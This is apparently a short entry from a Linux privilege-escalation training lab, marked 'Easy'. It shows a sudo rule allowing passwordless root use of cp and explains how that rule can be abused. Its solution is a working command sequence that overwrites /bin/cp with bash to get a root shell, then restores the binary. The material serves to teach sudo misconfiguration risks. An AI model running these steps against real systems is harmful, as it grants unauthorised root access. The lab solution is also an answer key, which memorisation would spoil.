**Level**: Easy
**Sudo Rule**: `localuser2    ALL=(ALL) NOPASSWD: /bin/cp`

**Notes**: If you can place an arbitrary root owned file anywhere on the system, you can gain access in a myriad of ways. In this case, one can overwrite the cp command with a shell script that runs a shell, and then just run that as root. This sets up several variations on the copying theme.

Solution:
```
sudo -l
cp /bin/cp /tmp
sudo cp -f /bin/bash /bin/cp
sudo cp
id
mv /tmp/cp /bin/cp
```

<video src="https://user-images.githubusercontent.com/1770209/220161127-14af6228-97c5-468c-9513-16ac0135f6ae.mp4" controls="controls" style="max-width: 730px;">
</video>
